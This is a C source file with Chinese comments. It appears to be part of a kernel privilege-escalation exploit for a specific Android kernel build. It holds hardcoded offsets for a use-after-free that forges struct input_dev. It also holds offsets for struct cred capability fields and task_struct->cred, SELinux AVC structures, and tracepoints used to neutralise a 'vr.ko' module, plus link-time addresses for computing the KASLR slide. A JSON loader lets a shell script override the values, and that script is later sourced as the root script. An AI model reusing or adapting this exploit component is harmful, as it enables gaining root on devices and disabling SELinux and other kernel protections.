/*
 * kernel_offsets.c - 内核偏移默认值（violin 6.18.21-abogki553682993）与 .sh 覆盖
 *
 * 默认值取自原来 exploit 里的 OFF_* 宏；运行期由 kernel_offsets_load_from_sh()
 * 从 .sh 内的第一段 {...} JSON 覆盖。键名 = 变量名，另兼容去掉 OFF_ 前缀的
 * 小写别名（OFF_TASK_CRED -> task_cred）。只处理扁平的 "key": number 或
 * "key": "0x..."，不依赖外部 JSON 库。
 *
 * AVC 结构偏移（OFF_AVC_SLOTS/OFF_NODE_LIST/OFF_NODE_FLAGS/OFF_AVD_FLAGS）
 * 默认按 5.10~6.18 的通用布局给；换内核 layout 时在 JSON 里覆盖。
 *
 * LINK_KSYS_WRITE_LR / LINK_SELINUX_AVC 是 6.18 hash+slide 兜底的链接期地址，
 * 换内核 build 必须一起改；JSON 里用全名覆盖（64 位，写 "0x..." 字符串最省事）。
 * 5.10~6.12 优先走 avc_lookup，不依赖这两个值；非 6.18 要强制兜底时，
 * 还必须在 JSON 里写 "ALLOW_SLIDE_AVC": 1（小写 allow_slide_avc 也认）。
 *
 * vr.ko 中和用 LINK_TRACE_SYS_EXIT（__tracepoint_sys_exit 链接地址，默认 0，
 * 必须由 JSON 给）+ OFF_TRACEPOINT_FUNCS（默认 0x38，6.6/6.12 覆盖成 0x48）；
 * 运行期地址 = 链接地址 + slide（仍由 LINK_KSYS_WRITE_LR 反推）+ 结构偏移。
 */

#include <ctype.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "kernel_offsets.h"
#include "patch_json.h"

/* ---- UAF 伪造 struct input_dev 的字段偏移 ---- */
uint32_t OFF_EVBIT      = 0x28u;
uint32_t OFF_SWBIT      = 0xC8u;
uint32_t OFF_SW         = 0x1C0u;
uint32_t OFF_NUM_VALS   = 0x5E8u;
uint32_t OFF_MAX_VALS   = 0x5ECu;
uint32_t OFF_VALS       = 0x5F0u;
uint32_t OFF_INHIBITED  = 0x618u;

/* ---- struct cred ---- */
uint32_t OFF_CRED_SGID           = 0x14u;
uint32_t OFF_CRED_EGID           = 0x1Cu;
uint32_t OFF_CRED_CAP_PERMITTED  = 0x38u;
uint32_t OFF_CRED_CAP_EFFECTIVE  = 0x40u;
uint32_t OFF_CRED_CAP_BSET       = 0x48u;
uint32_t OFF_CRED_CAP_INHERITABLE = 0;
uint32_t OFF_CRED_CAP_AMBIENT     = 0;

/* ---- task_struct ---- */
uint32_t OFF_TASK_CRED  = 0x908u;

/* ---- vr.ko 中和（__tracepoint_sys_exit->funcs） ---- */
uint64_t LINK_TRACE_SYS_EXIT  = UINT64_C(0);
uint32_t OFF_TRACEPOINT_FUNCS = 0x38u;   /* 6.18；6.6/6.12 用 0x48 */

/* ---- SELinux AVC ---- */
uint32_t OFF_AVC_SLOTS  = 0x08u;
uint32_t OFF_NODE_LIST  = 0x28u;
uint32_t OFF_NODE_FLAGS = 0x1Cu;
uint32_t OFF_AVD_FLAGS  = 0x10u;

/* ---- KASLR slide 反推（link-time 地址，随内核 build 变） ---- */
uint64_t LINK_KSYS_WRITE_LR = UINT64_C(0xffffffc080176ad4);
uint64_t LINK_SELINUX_AVC  = UINT64_C(0xffffffc082957e10);
bool g_link_slide_configured = false;

/* 在 JSON 文本里找 "key"，返回紧随其后的数值（支持 0x 前缀与带引号形式） */
static bool json_lookup_u64(const char *json, const char *key, uint64_t *out)
{
    char pattern[64];
    int plen = snprintf(pattern, sizeof(pattern), "\"%s\"", key);
    const char *p = json;

    if (plen <= 0 || (size_t)plen >= sizeof(pattern))
        return false;

    while ((p = strstr(p, pattern)) != NULL) {
        const char *q = p + plen;
        char *end = NULL;
        unsigned long long v;

        while (*q == ' ' || *q == '\t' || *q == '\r' || *q == '\n')
            q++;
        if (*q != ':') {
            p++;
            continue;
        }
        q++;
        while (*q == ' ' || *q == '\t' || *q == '\r' || *q == '\n')
            q++;

        if (*q == '"') {
            v = strtoull(q + 1, &end, 0);
            if (end == q + 1 || *end != '"')
                return false;
        } else {
            v = strtoull(q, &end, 0);
            if (end == q)
                return false;
        }
        *out = (uint64_t)v;
        return true;
    }
    return false;
}

/* 先按 OFF_XXX 找，再按去掉 OFF_ 的小写别名找 */
static bool off_lookup_u64(const char *json, const char *name, uint64_t *out)
{
    char alias[64];
    size_t len = strlen(name);

    if (json_lookup_u64(json, name, out))
        return true;

    if (len > 4 && strncmp(name, "OFF_", 4) == 0 && len - 4 < sizeof(alias)) {
        size_t i;

        for (i = 4; i <= len; i++)   /* 含结尾 NUL */
            alias[i - 4] = (char)tolower((unsigned char)name[i]);
        return json_lookup_u64(json, alias, out);
    }
    return false;
}

bool kernel_offsets_load_from_json(const char *json_text)
{
    unsigned applied = 0;

    /* 先清掉上一次的状态，避免 JSON 无效时残留旧的 opt-in */
    g_link_slide_configured = false;

    if (!json_text || !*json_text || !strchr(json_text, '{'))
        return false;

#define OFF_LOAD_U32(name)                                                   \
    do {                                                                     \
        uint64_t value = 0;                                                  \
        if (off_lookup_u64(json_text, #name, &value)) {                      \
            if (value <= UINT64_C(0xFFFFFFFF)) {                             \
                name = (uint32_t)value;                                      \
                applied++;                                                   \
            } else {                                                         \
                printf("[config] %s out of u32 range, ignored\n", #name);    \
            }                                                                \
        }                                                                    \
    } while (0)

    OFF_LOAD_U32(OFF_EVBIT);
    OFF_LOAD_U32(OFF_SWBIT);
    OFF_LOAD_U32(OFF_SW);
    OFF_LOAD_U32(OFF_NUM_VALS);
    OFF_LOAD_U32(OFF_MAX_VALS);
    OFF_LOAD_U32(OFF_VALS);
    OFF_LOAD_U32(OFF_INHIBITED);

    OFF_LOAD_U32(OFF_CRED_SGID);
    OFF_LOAD_U32(OFF_CRED_EGID);
    OFF_LOAD_U32(OFF_CRED_CAP_PERMITTED);
    OFF_LOAD_U32(OFF_CRED_CAP_EFFECTIVE);
    OFF_LOAD_U32(OFF_CRED_CAP_BSET);
    OFF_LOAD_U32(OFF_CRED_CAP_INHERITABLE);
    OFF_LOAD_U32(OFF_CRED_CAP_AMBIENT);

    OFF_LOAD_U32(OFF_TASK_CRED);
    OFF_LOAD_U32(OFF_TRACEPOINT_FUNCS);
    OFF_LOAD_U32(OFF_AVC_SLOTS);
    OFF_LOAD_U32(OFF_NODE_LIST);
    OFF_LOAD_U32(OFF_NODE_FLAGS);
    OFF_LOAD_U32(OFF_AVD_FLAGS);

#undef OFF_LOAD_U32

/* 链接期地址是 64 位，单独走一遍；键名就用 LINK_* 全名 */
#define LOAD_U64(name)                                                       \
    do {                                                                     \
        uint64_t value = 0;                                                  \
        if (off_lookup_u64(json_text, #name, &value)) {                      \
            name = value;                                                    \
            applied++;                                                       \
        }                                                                    \
    } while (0)

    LOAD_U64(LINK_KSYS_WRITE_LR);
    LOAD_U64(LINK_SELINUX_AVC);
    LOAD_U64(LINK_TRACE_SYS_EXIT);

    {
        uint64_t allow = 0, probe = 0;
        /*
         * 只有显式 opt-in 才允许非 6.18 使用 slide：脚本里可能本来就带着
         * 6.18 的 LINK_* 默认值，不能仅凭“键存在”就放行。
         */
        if ((json_lookup_u64(json_text, "ALLOW_SLIDE_AVC", &allow) ||
             json_lookup_u64(json_text, "allow_slide_avc", &allow)) &&
            allow &&
            off_lookup_u64(json_text, "LINK_KSYS_WRITE_LR", &probe) &&
            off_lookup_u64(json_text, "LINK_SELINUX_AVC", &probe)) {
            g_link_slide_configured = true;
            printf("[config] ALLOW_SLIDE_AVC=1, LINK_* fallback enabled\n");
        }
    }

#undef LOAD_U64

    printf("[config] kernel_offsets: %u value(s) from JSON\n", applied);
    return true;
}

bool kernel_offsets_load_from_sh(const char *sh_path)
{
    if (!sh_path || !*sh_path)
        return false;

    /* 同一个路径也是收尾要 source 的脚本，先记下来 */
    strncpy(g_root_script_path, sh_path, sizeof(g_root_script_path) - 1);
    g_root_script_path[sizeof(g_root_script_path) - 1] = '\0';

    if (g_patch_json[0] == '\0' &&
        !load_patch_json_from_file(sh_path, g_patch_json, sizeof(g_patch_json))) {
        printf("[config] kernel_offsets: %s 里没有 JSON 偏移块\n", sh_path);
        return false;
    }

    printf("[config] kernel_offsets: JSON payload %zu bytes from %s\n",
           strlen(g_patch_json), sh_path);
    return kernel_offsets_load_from_json(g_patch_json);
}
